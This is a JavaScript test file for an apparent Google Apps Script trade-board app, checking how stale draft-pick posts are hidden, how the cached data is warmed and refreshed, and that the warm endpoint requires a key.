test('hide: posts the cleanup would remove are left out of the data at once; the sheet is not touched', () => {
  const w = world();
  board(w, STALE_BOARD);
  const d = JSON.parse(w.api.getData(false));
  assert.deepEqual(shown(d), ['Alpha|LTA|Rival|2|', 'Bravo|LTA|Master|1|1']);
  assert.equal(d.hiddenPosts, 3);
  assert.equal(left(w).length, 5);                                    // nothing deleted
  assert.ok(d.postsAt > 0);
});

test('hide: exactly the posts the cleanup removes (same rule)', () => {
  const a = world(); board(a, STALE_BOARD);
  const d = JSON.parse(a.api.getData(false));
  const b = world(); board(b, STALE_BOARD);
  b.api.pruneBoard_(false);
  assert.deepEqual(shown(d), b.tradeBlock.cells.slice(3).filter((r) => r.some((v) => v !== undefined && v !== '')).map((r) => r.slice(0, 5).join('|')));
});

test('hide: nothing is hidden when Picks Data looks wrong (error cell, far fewer picks than the last cleanup, most posts would go)', () => {
  let w = world(); board(w, STALE_BOARD);
  w.book.getSheetByName('Picks Data').cells[2][3] = '#REF!';
  let d = JSON.parse(w.api.getData(false));
  assert.equal(d.posts.length, 5); assert.equal(d.hiddenPosts, 0);
  w = world(); board(w, STALE_BOARD); w.props.PRUNE_PICKS = '100';
  d = JSON.parse(w.api.getData(false));
  assert.equal(d.posts.length, 5); assert.equal(d.hiddenPosts, 0);
  w = world();
  const list = []; for (let i = 0; i < 12; i++) list.push(['Bravo', 'LTA', 'Rival', 1, '', '', '']);   // 12 stale posts
  list.push(['Alpha', 'LTA', 'Rival', 2, '', '', '']);
  board(w, list);
  d = JSON.parse(w.api.getData(false));
  assert.equal(d.hiddenPosts, 0);
  assert.equal(d.posts.length, 13);                                  // all shown, as the cleanup would stop too
});

test('hide: Admin test rows, unknown tiers and unknown GMs always show', () => {
  const w = world();
  w.api.savePost_({ action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1, discordId: '444', roles: [ADMIN] });   // grows the sheet to the Posted by column
  Object.assign(w.tradeBlock.cells[3], { 1: 'LTA', 3: '7', 7: 'TEST admin1' });   // make it a leftover row from the old Test mode
  w.tradeBlock.cells.push(['Alpha', 'LTA', 'Nope', '1', '', '', ''], ['Ghost', 'LTA', 'Rival', '1', '', '', '']);
  w.cache.remove('dba_v1_ptr');
  const d = JSON.parse(w.api.getData(false));
  assert.equal(d.posts.length, 3); assert.equal(d.hiddenPosts, 0);
});

test('hide: still applied after a save (no full re-read), and every new copy has a later postsAt', async () => {
  const w = world();
  board(w, [['ArcFives', 'LTA', 'Rival', 2, 4, '', '']]);            // stale
  const first = JSON.parse(w.api.getData(false));
  assert.equal(first.posts.length, 0); assert.equal(first.hiddenPosts, 1);
  await new Promise((r) => setTimeout(r, 5));
  const after = saved(w.api.savePost_({ action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, discordId: '111', roles: [] }));
  assert.deepEqual(shown(after), ['Alpha|LTA|Rival|2|']);
  assert.equal(after.hiddenPosts, 1);
  assert.equal(after.builtAt, first.builtAt);                         // picks were not re-read
  assert.ok(after.postsAt > first.postsAt);
});

test('warm: re-reads a missing or older copy, skips a fresh one, never throws', () => {
  const w = world();
  let o = w.api.warmNow_();
  assert.deepEqual(JSON.parse(JSON.stringify(o)), { ok: true, rebuilt: true });
  o = w.api.warmNow_();
  assert.equal(o.rebuilt, false); assert.ok(o.age >= 0 && o.age < 50);
  // make the cached copy 60 s old
  const j = JSON.parse(w.api.readCache_(w.cache, 'dba_v1'));
  j.builtAt -= 60000;
  w.api.writeCache_(w.cache, 'dba_v1', JSON.stringify(j), 420);
  w.book.getSheetByName('Picks Data').cells[1][5] = 'Bravo';          // a trade lands
  o = w.api.warmNow_();
  assert.equal(o.rebuilt, true);
  assert.equal(JSON.parse(w.api.getData(false)).picks[0][5], 'Bravo');
});

test('warm: a busy lock skips this minute; a failed read keeps the last good copy', () => {
  const w = world();
  w.api.warmNow_();
  const good = w.api.getData(false);
  const j = JSON.parse(w.api.readCache_(w.cache, 'dba_v1')); j.builtAt -= 60000;
  w.api.writeCache_(w.cache, 'dba_v1', JSON.stringify(j), 420);
  const realLock = w.ctx.LockService;
  w.ctx.LockService = { getScriptLock: () => ({ tryLock: () => false, releaseLock() {} }) };
  let o = w.api.warmNow_();
  assert.equal(o.busy, true); assert.equal(o.rebuilt, false);
  w.ctx.LockService = realLock;
  w.book.getSheetByName('Picks Data').cells[0][0] = 'Loading...';
  o = w.api.warmNow_();
  assert.equal(o.ok, false); assert.match(o.error, /not loaded/);
  assert.equal(JSON.parse(w.api.getData(false)).picks.length, JSON.parse(good).picks.length);
});

test('warm: needs the Worker key; the answer is a small status, never the data', () => {
  const w = world();
  assert.equal(JSON.parse(w.api.doGet({ parameter: { action: 'warm' } }).text).error, 'unauthorized');
  const o = JSON.parse(w.api.doGet({ parameter: { action: 'warm', key: 'gas-key' } }).text);
  assert.equal(o.ok, true);
  assert.equal(o.picks, undefined);
});
